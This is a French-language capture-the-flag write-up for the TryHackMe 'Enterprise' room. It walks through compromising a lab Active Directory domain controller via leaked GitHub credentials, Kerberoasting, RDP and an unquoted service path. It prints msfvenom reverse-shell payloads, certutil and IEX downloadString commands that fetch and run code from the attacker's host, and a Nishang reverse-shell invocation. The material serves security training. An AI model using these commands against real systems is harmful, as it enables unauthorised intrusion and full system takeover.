# Enterprise — TryHackMe Writeup

**Plateforme :** TryHackMe
**Room :** [Enterprise](https://tryhackme.com/room/enterprise)
**Difficulté :** Hard
**OS :** Windows Server 2019 (Active Directory — Domain Controller)
**Domaine :** `LAB.ENTERPRISE.THM` / DC : `LAB-DC`
**Tags :** `OSINT` `GitHub` `SMB` `Kerberoasting` `RDP` `PowerUp` `Unquoted Service Path` `Nishang` `ZeroTier` `Active Directory`

---

## Kill Chain

| Etape | Technique | Outil |
|---|---|---|
| Recon | Nmap full scan | `nmap -p- -sV -sC` |
| Enum HTTP port 80 | Page statique + robots.txt | `ffuf` |
| Enum SMB | Shares anonymes (Docs, Users) | `smbclient`, `smbmap` |
| OSINT | Page Atlassian -> GitHub Enterprise-THM | Navigateur |
| Credentials | Commit Git avec credentials hardcodes | GitHub commit history |
| Validation | CME + RPC enum domaine | `crackmapexec`, `rpcclient` |
| Kerberoasting | SPN bitbucket -> TGS hash | `GetUserSPNs.py` + `hashcat -m 13100` |
| Acces initial | RDP avec bitbucket | `xfreerdp`, `remmina` |
| User flag | Desktop bitbucket | `type user.txt` |
| PrivEsc | Unquoted Service Path (zerotieroneservice) | `PowerUp.ps1` + `Nishang` |
| Root flag | Shell SYSTEM via service abuse | `nc -lvnp 443` |

---

## Phase 1 — Reconnaissance (Nmap)

```bash
export IP=<TARGET_IP>
echo "$IP lab.enterprise.thm lab-dc.lab.enterprise.thm enterprise.thm" >> /etc/hosts

# Scan complet
nmap -T4 -p- -sC -sV -oA enterprise_scan $IP
```

**Ports cles :**
- `80/tcp` — Microsoft IIS 10.0 (page "Keep Out")
- `88/tcp` — Kerberos
- `139/445/tcp` — SMB
- `389/636/tcp` — LDAP (Domain: `ENTERPRISE.THM`)
- `3389/tcp` — RDP (revele `LAB-DC.LAB.ENTERPRISE.THM`, Windows 10.0.17763)
- `5985/tcp` — WinRM
- `7990/tcp` — **IIS 10.0 — Atlassian login page** (port cle !)

> Toujours scanner tous les ports (`-p-`) : le port 7990 (Atlassian) est critique et souvent manque.

---

## Phase 2 — Enumeration Web

### Port 80 (IIS)

```bash
ffuf -u http://$IP/FUZZ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -mc 200,301
# Resultat : /robots.txt uniquement -> impasse
```

### Port 7990 (Atlassian / Bitbucket Server)

La page Atlassian sur le port 7990 affiche un commentaire clef :
> "Reminder to all Enterprise-THM employees: we are migrating to GitHub"

---

## Phase 3 — OSINT GitHub (point d entree)

Le commentaire Atlassian indique une migration vers GitHub. Rechercher l organisation :

1. Aller sur **github.com** -> rechercher `Enterprise-THM`
2. Dans la section **People**, trouver le developpeur : `Nik-enterprise-dev`
3. Il possede un repo contenant un script PowerShell (`Get-ADComputer`)
4. Les variables `$userName` et `$userPassword` sont vides dans le commit actuel
5. **Regarder l historique des commits** -> le commit initial contient les credentials hardcodes !

```
Credentials trouves dans le commit initial de Nik :
Username : nik
Password : ToastyBoi!
```

> Valider les credentials avec CrackMapExec :
```bash
crackmapexec smb $IP -u nik -p 'ToastyBoi!'
# [+] LAB-ENTERPRISE\nik:ToastyBoi! (Pwn3d: False)
```

---

## Phase 4 — Enumeration SMB + RPC

### Shares SMB (anonyme)

```bash
smbmap -H $IP -u guest
# Docs  -> READ
# Users -> READ
# IPC$  -> NO ACCESS

# Verifier le share Docs
smbclient //$IP/Docs -U guest
# RSA-Secured-Document-PII.docx (chiffre -> impasse)

# Verifier le share Users
smbclient //$IP/Users -U guest
# Enumerer les dossiers -> trouver PowerShell\PSReadLine\ConsoleHost_history.txt
# Contient des lignes de commandes et une mention de l utilisateur "replication"
```

### Enumeration via rpcclient (avec credentials nik)

```bash
rpcclient $IP -U 'LAB.ENTERPRISE.THM/nik%ToastyBoi!'
rpcclient $> enumdomusers
# [+] nik, bitbucket, replication, spooks, Administrator, ...
rpcclient $> enumdomgroups
```

### Enumeration etendue avec CrackMapExec

```bash
crackmapexec smb $IP -u nik -p 'ToastyBoi!' --users --groups --pass-pol
```

### Identifier les membres du groupe Remote Desktop Users

```bash
# Avec ldapdomaindump
ldapdomaindump -u 'LAB.ENTERPRISE.THM\nik' -p 'ToastyBoi!' $IP
# -> bitbucket est membre de "Remote Desktop Users" -> peut RDP sur LAB-DC
```

---

## Phase 5 — Kerberoasting (bitbucket)

`nik` est un utilisateur de domaine valide -> on peut demander les TGS pour les comptes avec SPN.

```bash
impacket-GetUserSPNs LAB.ENTERPRISE.THM/nik:'ToastyBoi!' -dc-ip $IP -request -outputfile tgs_hashes.txt
# SPN trouve : bitbucket (HTTP/LAB-DC.LAB.ENTERPRISE.THM)
# Hash TGS recupere dans tgs_hashes.txt
```

### Crack du hash Kerberoast

```bash
hashcat -a 0 -m 13100 tgs_hashes.txt /usr/share/wordlists/rockyou.txt
# OU
john --wordlist=/usr/share/wordlists/rockyou.txt tgs_hashes.txt
```

> Mot de passe bitbucket : `littleredbucket`

---

## Phase 6 — Acces initial via RDP (bitbucket)

```bash
# Methode 1 : xfreerdp
xfreerdp /v:LAB.ENTERPRISE.THM /u:bitbucket /p:littleredbucket /d:LAB.ENTERPRISE.THM

# Methode 2 : remmina
remmina -c rdp://LAB.ENTERPRISE.THM\\bitbucket:littleredbucket@$IP
```

> Session RDP obtenue sur `LAB-DC` en tant que `bitbucket`.

### User Flag

```powershell
type C:\Users\bitbucket\Desktop\user.txt
```

---

## Phase 7 — Privilege Escalation (Unquoted Service Path)

### Obtenir un shell Meterpreter

```bash
# Sur Kali : creer le payload
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<TON_IP_THM> LPORT=4444 -f exe -o shell.exe

# Lancer un serveur HTTP
python3 -m http.server 8080

# Lancer le handler Metasploit
msfconsole -q
msf6 > use exploit/multi/handler
msf6 > set payload windows/x64/meterpreter/reverse_tcp
msf6 > set LHOST tun0
msf6 > set LPORT 4444
msf6 > run
```

```powershell
# Depuis la session RDP (bitbucket), telecharger et executer le payload
certutil -urlcache -f http://<TON_IP_THM>:8080/shell.exe shell.exe
.\shell.exe
```

### Charger PowerUp (enum des vecteurs PrivEsc)

```powershell
# Depuis le shell Meterpreter -> lancer PowerShell
meterpreter > load powershell
meterpreter > powershell_shell

# Charger PowerUp en memoire
IEX(New-Object Net.Webclient).downloadString('http://<TON_IP_THM>:8080/PowerUp.ps1')
Invoke-AllChecks
```

**PowerUp detecte :**
- Service `zerotieroneservice` avec un **chemin non entre guillemets**
- Chemin : `C:\Program Files (x86)\Zero Tier\Zero Tier One\ZeroTierOne.exe`
- `bitbucket` a les droits **d ecriture** sur `C:\Program Files (x86)\Zero Tier\`

### Comprendre l exploit (Unquoted Service Path)

Windows cherche le binaire du service dans cet ordre :
```
C:\Program.exe                              <- verifie en premier
C:\Program Files.exe
C:\Program Files (x86)\Zero.exe
C:\Program Files (x86)\Zero Tier\Zero.exe  <- notre payload ici !
C:\Program Files (x86)\Zero Tier\Zero Tier One\ZeroTierOne.exe
```

En placant un executable `Zero.exe` dans `C:\Program Files (x86)\Zero Tier\`, il sera execute a la place du vrai service au prochain demarrage !

### Methode 1 : Exploitation via PowerUp (recommandee)

```powershell
# Charger Nishang en memoire
IEX(New-Object Net.Webclient).downloadString('http://<TON_IP_THM>:8080/Invoke-PowerShellTcp.ps1')

# Utiliser la fonction d abus de PowerUp pour remplacer le binaire du service
# PowerUp cree automatiquement un exe malveillant
Invoke-ServiceAbuse -Name 'zerotieroneservice' -Command "powershell -c IEX(New-Object Net.Webclient).downloadString('http://<TON_IP_THM>:8080/Invoke-PowerShellTcp.ps1'); Invoke-PowerShellTcp -Reverse -IPAddress <TON_IP_THM> -Port 443"
```

### Methode 2 : Exploitation manuelle avec msfvenom

```bash
# Sur Kali : creer le payload nomme Zero.exe
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<TON_IP_THM> LPORT=5555 -f exe -o Zero.exe

# Lancer un deuxieme handler sur le port 5555
```

```powershell
# Uploader Zero.exe dans le dossier vulnerable
# Via Meterpreter :
meterpreter > upload /home/kali/Zero.exe "C:\\Program Files (x86)\\Zero Tier\\Zero.exe"

# Demarrer le service depuis la session RDP
sc start zerotieroneservice
# OU
Start-Service zerotieroneservice
```

### Demarrer le listener Nishang

```bash
# Sur Kali
nc -lvnp 443
```

### Demarrer le service depuis la session RDP

```powershell
# Dans la session RDP (ou depuis le shell Meterpreter)
sc start zerotieroneservice
# OU
Start-Service zerotieroneservice
```

> Shell recu en tant que `NT AUTHORITY\SYSTEM` !

---

## Phase 8 — Root Flag

```cmd
type C:\Users\Administrator\Desktop\root.txt
```

---

## Points Cles a Retenir

- **OSINT GitHub** : toujours consulter l historique des commits, pas seulement le code actuel. Les credentials supprimes restent visibles dans l historique.
- **Port 7990** : scanner tous les ports (`-p-`) est indispensable pour trouver les services non standards.
- **Kerberoasting** : tout compte de domaine valide peut effectuer un Kerberoast. Peu d outils necessaires, impact maximal.
- **Unquoted Service Path** : verifiable manuellement avec `wmic service get name,pathname,startmode | findstr /i "auto" | findstr /v "c:\windows"` ou automatiquement via PowerUp.
- **Nishang** : Invoke-PowerShellTcp est un classique pour obtenir un shell PowerShell stable sur Windows.

---

## Recap des Flags

| Flag | Emplacement |
|---|---|
| `user.txt` | `C:\Users\bitbucket\Desktop\user.txt` |
| `root.txt` | `C:\Users\Administrator\Desktop\root.txt` |

---

## References

- https://www.misecurity.net/tryhackme-enterprise-walkthrough2/
- https://systemweakness.com/enterprise-walkthrough-tryhackme-room-dbee75f23da2
- https://infosecwriteups.com/enterprise-active-directory-room-from-tryhackme-87f8738efc96
- https://rcenetsec.com/tryhackme-enterprise-writeup/
- https://github.com/PowerShellMafia/PowerSploit/blob/master/Privesc/PowerUp.ps1
- https://github.com/samratashok/nishang/blob/master/Shells/Invoke-PowerShellTcp.ps1

---

*Writeup genere le 06/05/2026*
